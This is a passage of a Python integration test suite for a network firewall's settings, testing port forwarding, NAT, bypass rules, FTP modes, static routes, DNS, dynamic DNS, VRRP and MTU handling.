        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","443","DST_LOCAL","true","PROTOCOL","TCP",test_untangle_com_ip,443),'portForwardRules')
        wan_address = global_functions.uvmContext.networkManager().getFirstWanAddress()
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri=f"https://{wan_address}/test/testPage1.html") + " 2>&1 | grep -q text123")
        set_htp_https_ports( orig_ports[0], orig_ports[1])
        assert(result == 0)

    # test hairpin port forward (back to original client)
    def test_026_port_forward_hairpin(self):
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","11234","DST_LOCAL","true","PROTOCOL","TCP",remote_control.client_ip,11234),'portForwardRules')
        remote_control.run_command("nohup netcat -l -p 11234 >/dev/null 2>&1",stdout=False,nowait=True)
        result = remote_control.run_command("echo test | netcat -q0 %s 11234" % global_functions.uvmContext.networkManager().getFirstWanAddress())
        print(("result: %s" % str(result)))
        assert(result == 0)

    # test port forward to multiple ports (tcp port 80,443)
    def test_027_port_forward_multiport(self):
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","80,443","DST_ADDR","1.2.3.4","PROTOCOL","TCP",test_untangle_com_ip,None),'portForwardRules')
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri=f"http://1.2.3.4/test/testPage1.html") + " 2>&1 | grep -q text123")
        assert(result == 0)
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri=f"https://1.2.3.4/test/testPage1.html") + " 2>&1 | grep -q text123")
        assert(result == 0)

    # test a port forward from outside if possible
    def test_030_port_forward_inbound(self):
        # We will use iperf_server for this test. Test to see if we can reach it.
        iperf_avail = global_functions.verify_iperf_configuration(wan_ip)
        if (not iperf_avail):
            raise unittest.SkipTest("IperfServer test client unreachable, skipping alternate port forwarding test")
        # Also test that it can probably reach us (we're on a 10.x network)
        if not device_in_office:
            raise unittest.SkipTest("Not on office network, skipping")

        # start netcat on client
        remote_control.run_command("nohup netcat -l -p 11245 >/dev/null 2>&1",stdout=False,nowait=True)

        # port forward 11245 to client box
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","11245","DST_LOCAL","true","PROTOCOL","TCP",remote_control.client_ip,"11245"),'portForwardRules')

        # try connecting to netcat on client from "outside" box
        result = remote_control.run_command("echo test | netcat -q0 " + wan_ip + " 11245", host=global_functions.iperf_server)
        assert (result == 0)

    # test a port forward from outside if possible
    def test_040_port_forward_udp_inbound(self):
        # We will use iperf server and iperf for this test.
        # Also test that it can probably reach us (we're on a 10.x network)
        if not device_in_office:
            raise unittest.SkipTest("Not on office network, skipping")
        iperfAvail = global_functions.verify_iperf_configuration(wan_ip)
        if (not iperfAvail):
            raise unittest.SkipTest("iperf_server " + global_functions.iperf_server + " is unreachable, skipping")
        # Only if iperf is used
        # if not iperfResult:
        #     raise unittest.SkipTest("Iperf server not reachable")

        # port forward UDP 5000 to client box
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","5000","DST_LOCAL","true","PROTOCOL","UDP",remote_control.client_ip,"5000"),'portForwardRules')

        # start netcat on client
        remote_control.run_command("rm -f /tmp/netcat.udp.recv.txt")
        remote_control.run_command("nohup netcat -l -u -p 5000 >/tmp/netcat.udp.recv.txt",stdout=False,nowait=True)

        remote_control.run_command("echo test| netcat -q0 -w1 -u " + wan_ip + " 5000",host=global_functions.iperf_server)

        result = remote_control.run_command("grep test /tmp/netcat.udp.recv.txt")

        # send UDP packets through the port forward
        # UDP_speed = global_functions.get_udp_download_speed( receiverIP=remote_control.client_ip, senderIP=global_functions.iperf_server, targetIP=wan_ip )
        # assert (UDP_speed >  0.0)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
        assert ( result == 0 )

    # test a NAT rules
    def test_050_nat_rule(self):
        # check if more than one WAN
        index_of_wans = global_functions.get_wan_tuples()
        if (len(index_of_wans) < 2):
            raise unittest.SkipTest("Need at least two public static WANS for test_050_natRule")

        for wan in index_of_wans:
            nuke_first_level_rule("natRules")
            # Create NAT rule for port 80
            set_first_level_rule(create_nat_rule("test out " + wan[1], "DST_PORT","80",wan[1]),"natRules")
            # Determine current outgoing IP
            result = global_functions.get_public_ip_address()
            assert (result == wan[2])

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

    # Test that bypass rules bypass apps
    def test_060_bypass_rules(self):
        app_fw = None
        if (global_functions.uvmContext.appManager().isInstantiated("firewall")):
            if NetworkTests.skip_instantiated():
                raise unittest.SkipTest('app %s already instantiated' % "firewall")
        app_fw = global_functions.uvmContext.appManager().instantiate("firewall", default_policy_id)
        nuke_first_level_rule('bypassRules')
        # verify port 80 is open
        result1 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri=f"http://test.untangle.com"))
        # Block port 80 and verify it's closed
        append_firewall_rule(app_fw, create_single_condition_firewall_rule("DST_PORT","80"))
        result2 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri=f"http://test.untangle.com/"))

        # add bypass rule for the client and enable bypass logging
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['bypassRules']['list'].append( create_bypass_condition_rule("SRC_ADDR",remote_control.client_ip) )
        netsettings['logBypassedSessions'] = True
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # verify the client can still get out (and that the traffic is bypassed)
        result3 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri=f"http://test.untangle.com/"))

        events = global_functions.get_events('Network','Bypassed Sessions',None,100)

        global_functions.uvmContext.appManager().destroy( app_fw.getAppSettings()["id"] )
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
        assert (result1 == 0)
        assert (result2 != 0)
        assert (result3 == 0)

        assert(events != None)
        found = global_functions.check_events( events.get('list'), 100,
                                               "s_server_addr", test_untangle_com_ip,
                                               "c_client_addr", remote_control.client_ip,
                                               "local_addr", remote_control.client_ip,
                                               "remote_addr", test_untangle_com_ip,
                                               "s_server_port", 80)
        assert(found)

    # Test FTP (outbound) in active and passive modes
    @pytest.mark.failure_in_podman
    def test_070_ftp_modes(self):
        nuke_first_level_rule('bypassRules')

        pasv_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        port_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", extra_arguments="--no-passive-ftp", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        epsv_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, extra_arguments="--epsv", uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        eprt_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, extra_arguments="--eprt -P -", uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        print(("port_result: %i eprt_result: %i pasv_result: %i epsv_result: %i" % (port_result,eprt_result,pasv_result,epsv_result)))
        assert (pasv_result == 0)
        if not device_is_pppoe:
            assert (port_result == 0)
        # assert (epsv_result == 0) # won't fix NGFW-1449
        # assert (eprt_result == 0) # won't fix NGFW-1449

    # Test FTP (outbound) in active and passive modes with a firewall block all rule (firewall should pass related sessions without special rules)
    @pytest.mark.failure_in_podman
    def test_071_ftp_modes_firewalled(self):
        app_fw = None
        if (global_functions.uvmContext.appManager().isInstantiated("firewall")):
            print(("ERROR: App %s already installed" % "firewall"))
            raise Exception('app %s already instantiated' % "firewall")
        app_fw = global_functions.uvmContext.appManager().instantiate("firewall", default_policy_id)

        nuke_first_level_rule('bypassRules')

        append_firewall_rule(app_fw, create_single_condition_firewall_rule("DST_PORT","21", blocked=False))
        append_firewall_rule(app_fw, create_single_condition_firewall_rule("PROTOCOL","TCP", blocked=True))

        pasv_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        port_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", extra_arguments="--no-passive-ftp", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        epsv_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, extra_arguments="--epsv", uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        eprt_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, extra_arguments="--eprt -P -", uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))

        global_functions.uvmContext.appManager().destroy( app_fw.getAppSettings()["id"] )
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        print(("port_result: %i eprt_result: %i pasv_result: %i epsv_result: %i" % (port_result,eprt_result,pasv_result,epsv_result)))
        assert (pasv_result == 0)
        if not device_is_pppoe:
            assert (port_result == 0)
        # assert (epsv_result == 0) # won't fix NGFW-1449
        # assert (eprt_result == 0) # won't fix NGFW-1449

    # Test FTP (outbound) in active and passive modes with bypass
    @pytest.mark.failure_in_podman
    def test_072_ftp_modes_bypassed(self):
        set_first_level_rule(create_bypass_condition_rule("DST_PORT","21"),'bypassRules')

        pasv_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        port_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", extra_arguments="--no-passive-ftp", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        epsv_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, extra_arguments="--epsv", uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        eprt_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, extra_arguments="--eprt -P -", uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        print(("port_result: %i eprt_result: %i pasv_result: %i epsv_result: %i" % (port_result,eprt_result,pasv_result,epsv_result)))
        assert (pasv_result == 0)
        if not device_is_pppoe:
            assert (port_result == 0)
        # assert (epsv_result == 0) # won't fix NGFW-1449
        # assert (eprt_result == 0) # won't fix NGFW-1449

    # Test FTP (outbound) in active and passive modes with bypass with a block all rule in forward filter rules. It should pass RELATED session automatically
    @pytest.mark.failure_in_podman
    def test_073_ftp_modes_bypassed_filtered(self):
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['bypassRules']['list'] = [ create_bypass_condition_rule("DST_PORT","21") ]
        netsettings['filterRules']['list'] = [ create_filter_rules("DST_PORT","21","PROTOCOL","TCP",False), create_filter_rules("DST_PORT","1-65535","PROTOCOL","TCP",True) ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        pasv_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        port_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", extra_arguments="--no-passive-ftp", user=self.ftpUserName, password=self.ftpPassword, uri=f"ftp://{global_functions.ftp_server}/{ftp_file_name}"))
        epsv_result = remote_control.run_command("curl --user "+ self.ftpUserName + ":" + self.ftpPassword + " --epsv -s -o /dev/null ftp://" + global_functions.ftp_server + "/" + ftp_file_name)
        eprt_result = remote_control.run_command("curl --user "+ self.ftpUserName + ":" + self.ftpPassword + " --eprt -P - -s -o /dev/null ftp://" + global_functions.ftp_server + "/" + ftp_file_name)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        print(("port_result: %i eprt_result: %i pasv_result: %i epsv_result: %i" % (port_result,eprt_result,pasv_result,epsv_result)))
        assert (pasv_result == 0)
        if not device_is_pppoe:
            assert (port_result == 0)
        # assert (epsv_result == 0) # won't fix NGFW-1449
        # assert (eprt_result == 0) # won't fix NGFW-1449

    # Test FTP (inbound) in active and passive modes (untangle-vm should add port forwards for RELATED session)
    def test_074_ftp_modes_incoming(self):
        if not run_ftp_inbound_tests:
            raise unittest.SkipTest("remote client does not have ftp server")
        if not device_in_office:
            raise unittest.SkipTest("Not on office network, skipping")

        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","21","DST_LOCAL","true","PROTOCOL","TCP",remote_control.client_ip,""),'portForwardRules')

        pasv_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)
        port_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", extra_arguments="--no-passive-ftp", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)
        epsv_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", extra_arguments="--epsv", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)
        eprt_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", extra_arguments="--eprt -P -", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        print(("port_result: %i eprt_result: %i pasv_result: %i epsv_result: %i" % (port_result,eprt_result,pasv_result,epsv_result)))
        assert (pasv_result == 0)
        if not device_is_pppoe:
            assert (port_result == 0)
        # assert (epsv_result == 0) # won't fix NGFW-1449
        # assert (eprt_result == 0) # won't fix NGFW-1449

    # Test FTP (inbound) in active and passive modes with bypass (nf_nat_ftp should add port forwards for RELATED session, nat filters should allow RELATED)
    def test_075_ftp_modes_incoming_bypassed(self):
        if not run_ftp_inbound_tests:
            raise unittest.SkipTest("remote client does not have ftp server")
        if not device_in_office:
            raise unittest.SkipTest("Not on office network, skipping")
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['bypassRules']['list'] = [ create_bypass_condition_rule("DST_PORT","21") ]
        netsettings['portForwardRules']['list'] = [ create_port_forward_triple_condition("DST_PORT","21","DST_LOCAL","true","PROTOCOL","TCP",remote_control.client_ip,"") ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        pasv_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)
        port_result = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", extra_arguments="--no-passive-ftp", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)
        epsv_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", extra_arguments="--epsv", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)
        eprt_result = remote_control.run_command(global_functions.build_curl_command(output_file="/dev/null", extra_arguments="--eprt -P -", uri=f"ftp://{wan_ip}/{ftp_file_name}"), host=office_ftp_client)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        print(("port_result: %i eprt_result: %i pasv_result: %i epsv_result: %i" % (port_result,eprt_result,pasv_result,epsv_result)))
        assert (pasv_result == 0)
        if not device_is_pppoe:
            assert (port_result == 0)
        # assert (epsv_result == 0) # won't fix NGFW-1449
        # assert (eprt_result == 0) # won't fix NGFW-1449

    # Test static route that routing test.untangle.com to 127.0.0.1 makes it unreachable
    def test_080_routes(self):
        preResult = remote_control.is_online()

        # add a route to 127.0.0.1 to blackhole that IP
        set_first_level_rule(create_route_rule(test_untangle_com_ip,32,"127.0.0.1"),'staticRoutes')

        postResult = remote_control.run_command(global_functions.build_wget_command(uri="http://test.untangle.com"))

        # restore setting before validating results
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert (preResult == 0)
        assert (postResult != 0)

    # Test static DNS entry
    def test_090_static_dns_entry(self):
        # Test static entries in Config -> Networking -> Advanced -> DNS
        if device_is_pppoe:
            raise unittest.SkipTest("PPPoE WAN IP is on ISP-side network and unreachable from remote_control client")
        nuke_dns_rules()
        add_dns_rule(create_dns_rule(global_functions.ftp_server,"www.foobar.com"))
        result_mod = remote_control.run_command("host -R3 -4 www.foobar.com " + wan_ip, stdout=True)
        # print("Results of www.foobar.com <%s>" % result)
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        match = re.search(r'address \d{1,3}.\d{1,3}.\d{1,3}.\d{1,3}', result_mod)
        assert match is not None, f"DNS query produced no address line. host output: {result_mod!r}"
        ip_address_foobar = (match.group()).replace('address ','')
        # print("IP address of www.foobar.com <%s>" % ip_address_foobar)
        print(("Result expected:\"%s\" actual:\"%s\"" % (str(global_functions.ftp_server),str(ip_address_foobar))))
        assert(global_functions.ftp_server == ip_address_foobar)

    # Test dynamic hostname
    @pytest.mark.slow
    def test_100_dynamic_dns(self):
        """
        Dynamic DNS
        """
        if runtests.quick_tests_only:
            raise unittest.SkipTest("Skipping a time consuming test")
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        index_of_wans = global_functions.get_wan_tuples()
        if (len(index_of_wans) > 1):
            raise unittest.SkipTest("More than 1 WAN does not work with Dynamic DNS NGFW-5543")

        ddclient_cache_file = "/var/cache/ddclient/ddclient.cache"
        ddclient_file = "/etc/ddclient.conf"

        # Get the current WAN address
        # The standard target myip.dnsomatic.com does rate limiting, so we'll pause
        server_timeout=30
        print(f"getting outside IP adddress, waiting {server_timeout} to avoid host limiting...")
        sys.stdout.flush()
        time.sleep(30)
        outside_IP = global_functions.get_public_ip_address(base_URL="myip.dnsomatic.com",url_path="", localcall=True)
        print(f"outside_IP={outside_IP}")

        # Disable
        netsettings['dynamicDnsServiceEnabled'] = False
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # Get available dynamic host addresses
        names,x = global_functions.get_live_account_info("dyndns")
        if names == None:
            assert False, "unable to get dyndns names"
        dynamic_dns_hostname = names.split(",")[0]

        # Get dynamic host provider credentials
        dyn_DNS_user_name, dyn_DNS_password = global_functions.get_live_account_info(names)
        if dyn_DNS_user_name == None or dyn_DNS_user_name == "message":
            assert False, f"unable to get dyndns credentials for {dynamic_dns_hostname}"

        #
        # Reset settings to a bogus address
        #
        # Fixed configuration based on what we write with sync-settings.
        # We use this to force the host to a different IP address
        ddclient_file_config = f"""
## Auto Generated
## DO NOT EDIT. Changes will be overwritten.
pid=/var/run/ddclient.pid
protocol=dyndns2
login={dyn_DNS_user_name}
password={dyn_DNS_password}
ssl=yes
server=dynupdate.no-ip.com
{dynamic_dns_hostname}
"""
        print(ddclient_file_config)

        with open(ddclient_file, "w") as f:
            f.write(ddclient_file_config)

        # Clear cache
        if os.path.isfile(ddclient_cache_file):
            os.remove(ddclient_cache_file)

        # Manually set to the bogus address
        bogus_ip_address = "1.2.3.4"
        subprocess.call(["ddclient","-daemon=0","-use=ip", f"-ip={bogus_ip_address}"],stdout=subprocess.PIPE,stderr=subprocess.PIPE) # force it to run faster

        # Loop waiting until a DNS lookup returns bogus address
        loop_counter = 12
        dyn_IP_found = False
        while loop_counter > 0 and not dyn_IP_found:
            loop_counter -= 1
            dynIP = global_functions.get_hostname_ip_address(hostname=dynamic_dns_hostname)
            dynIP = dynIP.decode('utf8')
            print(f"reset: dynamic_dns_hostname={dynamic_dns_hostname}, dynIP={dynIP}")
            sys.stdout.flush()
            dyn_IP_found = False
            if bogus_ip_address == dynIP:
                dyn_IP_found = True
            else:
                time.sleep(10)
        assert dyn_IP_found, "reset succeeded"

        # Configure NGFW to use
        if os.path.isfile(ddclient_cache_file):
            os.remove(ddclient_cache_file)

        netsettings['dynamicDnsServiceEnabled'] = True
        netsettings['dynamicDnsServiceHostnames'] = dynamic_dns_hostname
        netsettings['dynamicDnsServiceName'] = "no-ip"
        netsettings['dynamicDnsServiceUsername'] = dyn_DNS_user_name
        netsettings['dynamicDnsServicePassword'] = dyn_DNS_password
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        loop_counter = 12
        dyn_IP_found = False
        while loop_counter > 0 and not dyn_IP_found:
            loop_counter -= 1
            dynIP = global_functions.get_hostname_ip_address(hostname=dynamic_dns_hostname)
            dynIP = dynIP.decode('utf8')
            print(f"verify: dynamic_dns_hostname={dynamic_dns_hostname}, outside_IP={outside_IP}, current dynIP={dynIP}")
            sys.stdout.flush()
            dyn_IP_found = False
            if outside_IP == dynIP:
                dyn_IP_found = True
            else:
                time.sleep(10)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert dyn_IP_found, "dynamnid DNS succeeded"

    # Test VRRP is active
    @pytest.mark.slow
    def test_110_vrrp(self):
        "Test that a VRRP alias is pingable"
        if runtests.quick_tests_only:
            raise unittest.SkipTest('Skipping a time consuming test')
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        # Find a static interface
        i=0
        interfaceNotFound = True
        for interface in netsettings['interfaces']['list']:
            if (interface['v4ConfigType'] == "STATIC" and not netsettings['interfaces']['list'][i].get('disabled')):
                interfaceNotFound = False
                break
            i += 1
        # Verify interface is found
        if interfaceNotFound:
            raise unittest.SkipTest("No static enabled interface found")
        interface = netsettings['interfaces']['list'][i]
        interfaceId = interface.get('interfaceId')
        interfaceIP = interface.get('v4StaticAddress')
        interfacePrefix = interface.get('v4StaticPrefix')
        interfaceNet = interfaceIP + "/" + str(interfacePrefix)
        print(("using interface: %i %s\n" % (interfaceId, interface.get('name'))))
        # get next IP not used

        # verify that this NIC is connected (otherwise keepalive wont claim address)
        try:
            result = subprocess.check_output(
                "ethtool " + interface.get('symbolicDev') + " 2>/dev/null | grep 'Link detected:'",
                shell=True,
                text=True
            )
            if "yes" not in result:
                raise unittest.SkipTest('LAN not connected')
        except Exception:
            raise unittest.SkipTest('LAN not connected')

        ipStep = 1
        loopCounter = 10
        vrrpIP = None
        ip = ipaddr.IPAddress(interfaceIP)
        while vrrpIP == None and loopCounter:
            # get next IP and test that it is unused
            newip = ip + ipStep
            # check to see if the IP is in network range
            if newip in ipaddr.IPv4Network(interfaceNet):
                pingResult = remote_control.run_command("ping -c 1 %s" % str(newip))
                if pingResult:
                    # new IP found
                    vrrpIP = newip
            else:
                # The IP is beyond the range of the network, go backward through the IPs
                ipStep = -1
            loopCounter -= 1
            ip = newip
        if (vrrpIP == None):
            raise unittest.SkipTest("No IP found for VRRP")

        # Set VRRP values
        netsettings['interfaces']['list'][i]['vrrpAliases'] = {
            "javaClass": "java.util.LinkedList",
            "list": [{
                    "javaClass": "com.untangle.uvm.network.InterfaceSettings$InterfaceAlias",
                    "staticAddress": str(vrrpIP),
                    "staticPrefix": 24
                    }]
            }
        netsettings['interfaces']['list'][i]['vrrpEnabled'] = True
        netsettings['interfaces']['list'][i]['vrrpId'] = 2
        netsettings['interfaces']['list'][i]['vrrpPriority'] = 1
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        for x in range(3):
            pingResult = remote_control.run_command("ping -c 1 %s" % str(vrrpIP))
            if pingResult == 0:
                break
        #Fix for ATS server, recheck if isVrrpMaster is taking time
        for x in range(4):
            isMaster = global_functions.uvmContext.networkManager().isVrrpMaster(interfaceId)
            if isMaster:
                print("VRRP master is enabled after {} iterations".format(str(x)))
                break
        onlineResults = remote_control.is_online()

        # Return to default network state
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert (isMaster)
        assert (pingResult == 0)
        assert (onlineResults == 0)

    @pytest.mark.slow
    def test_111_vrrp_health_setting_compatibility(self):
        """Verify the VRRP UVM health setting survives the settings APIs."""
        if runtests.quick_tests_only:
            raise unittest.SkipTest('Skipping a time consuming test')

        network_manager = global_functions.uvmContext.networkManager()
        config_path = "/etc/keepalived/keepalived.conf"
        test_settings = copy.deepcopy(orig_netsettings)

        vrrp_interface, vrrp_ip = setup_vrrp_test_interface(test_settings)
        if vrrp_interface is None:
            raise unittest.SkipTest("No suitable interface found for VRRP test")

        try:
            # Fresh and upgraded appliances always expose the new property.
            assert "vrrpHealthCheckEnabled" in orig_netsettings
            assert isinstance(orig_netsettings["vrrpHealthCheckEnabled"], bool)
            assert orig_netsettings["vrrpHealthCheckEnabled"] is False

            for enabled in (False, True):
                settings = copy.deepcopy(test_settings)
                settings["vrrpHealthCheckEnabled"] = enabled
                network_manager.setNetworkSettings(settings)

                current_settings = network_manager.getNetworkSettings()
                assert "vrrpHealthCheckEnabled" in current_settings
                assert current_settings["vrrpHealthCheckEnabled"] is enabled

                if os.path.isfile(config_path):
                    with open(config_path, "r") as config_file:
                        generated_config = config_file.read()

                    if enabled:
                        assert generated_config.count("vrrp_script chk_uvm") == 1
                        assert generated_config.count("track_script {") >= 1
                        assert "enable_script_security" in generated_config
                        assert 'script "/usr/share/untangle/bin/vrrp-uvm-status-check.sh"' in generated_config
                        assert "user root" in generated_config
                        assert "interval 5" in generated_config
                        assert "timeout 3" in generated_config
                        assert "fall 3" in generated_config
                        assert "rise 5" in generated_config
                        assert "init_fail" in generated_config
                        assert "weight 0" in generated_config
                        assert "state MASTER" in generated_config
                    else:
                        assert "vrrp_script chk_uvm" not in generated_config
                        assert "track_script" not in generated_config

            # Verify the generic settings conversion exposes the same value.
            generic_settings = network_manager.getNetworkSettingsV2()
            if isinstance(generic_settings, dict):
                assert "vrrpHealthCheckEnabled" in generic_settings
                assert generic_settings["vrrpHealthCheckEnabled"] is True
            else:
                assert generic_settings.getVrrpHealthCheckEnabled() is True

            # Restore original settings and verify cleanup within the try
            # block so assertion failures are reported normally.
            network_manager.setNetworkSettings(orig_netsettings)
            if os.path.isfile(config_path):
                with open(config_path, "r") as config_file:
                    restored_config = config_file.read()
                assert "vrrp_script chk_uvm" not in restored_config, \
                    "Health check directives still present after restoring original settings"
                assert "track_script" not in restored_config, \
                    "track_script still present after restoring original settings"
        finally:
            network_manager.setNetworkSettings(orig_netsettings)

    def test_112_vrrp_health_endpoint(self):
        """Verify the local UVM health endpoint and keepalived helper."""
        health_url = "http://127.0.0.1/uvm/status"
        helper_path = "/usr/share/untangle/bin/vrrp-uvm-status-check.sh"

        # Endpoint must return HTTP 200 from localhost when UVM is running.
        endpoint_result = subprocess.run(
            ["/bin/curl", "--silent", "--show-error",
             "--connect-timeout", "2", "--max-time", "5",
             "--output", "/dev/null",
             "--write-out", "%{http_code}", health_url],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            check=False
        )
        assert endpoint_result.returncode == 0, \
            "curl to health endpoint failed: %s" % endpoint_result.stderr
        assert endpoint_result.stdout.strip() == "200", \
            "Expected HTTP 200, got %s" % endpoint_result.stdout.strip()

        # Helper script must exist.
        assert os.path.isfile(helper_path), \
            "Health check helper not found at %s" % helper_path

        # Helper must exit 0 when UVM is healthy.
        helper_result = subprocess.run(
            [helper_path],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            check=False
        )
        assert helper_result.returncode == 0, \
            "Helper exited %d: %s" % (helper_result.returncode, helper_result.stderr)

        # Remote access must be rejected by Apache (Require local).
        lan_ip = global_functions.get_lan_ip()
        remote_http_code = remote_control.run_command(
            "curl --silent --output /dev/null --write-out '%%{http_code}' "
            "--connect-timeout 5 --max-time 10 "
            "http://%s/uvm/status" % lan_ip,
            stdout=True)
        assert remote_http_code.strip() != "200", \
            "Remote access to /uvm/status should be blocked, got HTTP 200"

    def test_120_mtu(self):
        # Test MTU settings

        # An Ethernet device's default MTU is set by the driver.
        # In most cases we've ever seen, it's 1500.  However, we don't know that for certain for all drivers.
        # This test assumes that we come in with the default value from the driver.
        # After the test is finished, we'll set back to what we found.

        # Common MTU values
        # None and 0 are "auto"
        mtus = [None, 0, 1460, 1500, 9000]

        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()

        # Perform MTU tests against WAN devices.
        # Since tests are run from LAN devices, if something goes bad, 
        # we won't put the system in a bad state.

        # Get WAN interfaces
        wan_physical_devices = []
        # PPPoE interfaces use a symbolic name like ppp0 on top of a physical name like eth0
        wan_pppoe_devices = {}
        default_mtu_values = []
        for interface in netsettings["interfaces"]["list"]:
            if interface["isWan"] is not True:
                continue
            if interface.get("configType") == 'DISABLED':
                continue
            physical_device = interface["physicalDev"]
            wan_physical_devices.append(physical_device)

            if interface["v4ConfigType"] == "PPPOE":
                wan_pppoe_devices[physical_device] = interface["symbolicDev"]

            # Get default MTU
            mtu_auto_value = None
            ip_addr_results = subprocess.check_output(f"ip link show {physical_device}", shell=True)
            re_value = re.search(r'mtu\s(\S+)', ip_addr_results.decode("utf-8"))
            if re_value:
                mtu_auto_value = re_value.group(1)
            default_mtu_values.append(mtu_auto_value)

        print(f"wan_physical_devices={wan_physical_devices}")
        print(f"wan_pppoe_devices={wan_pppoe_devices}")
        print(f"default_mtu_values={default_mtu_values}")

        # Probe each WAN device's hardware-enforced maxmtu (vNIC/driver dependent — e.g. virtio_net
        # without host_mtu rejects jumbo frames; vmxnet3 / most physical NICs accept 9000).
        # Drop MTU values that exceed any device's cap so the test stays portable across
        # hypervisors and prod hardware without false-failing on jumbo where unsupported.
        device_max_mtus = []
        for device in wan_physical_devices:
            link_show = subprocess.check_output(f"ip -d link show {device}", shell=True).decode("utf-8")
            max_mtu_match = re.search(r'maxmtu\s+(\d+)', link_show)
            device_max_mtus.append(int(max_mtu_match.group(1)) if max_mtu_match else 1500)
        min_supported_mtu = min(device_max_mtus) if device_max_mtus else 1500
        print(f"device_max_mtus={device_max_mtus} min_supported_mtu={min_supported_mtu}")
        mtus = [m for m in mtus if m is None or m == 0 or m <= min_supported_mtu]
        print(f"effective mtus={mtus}")

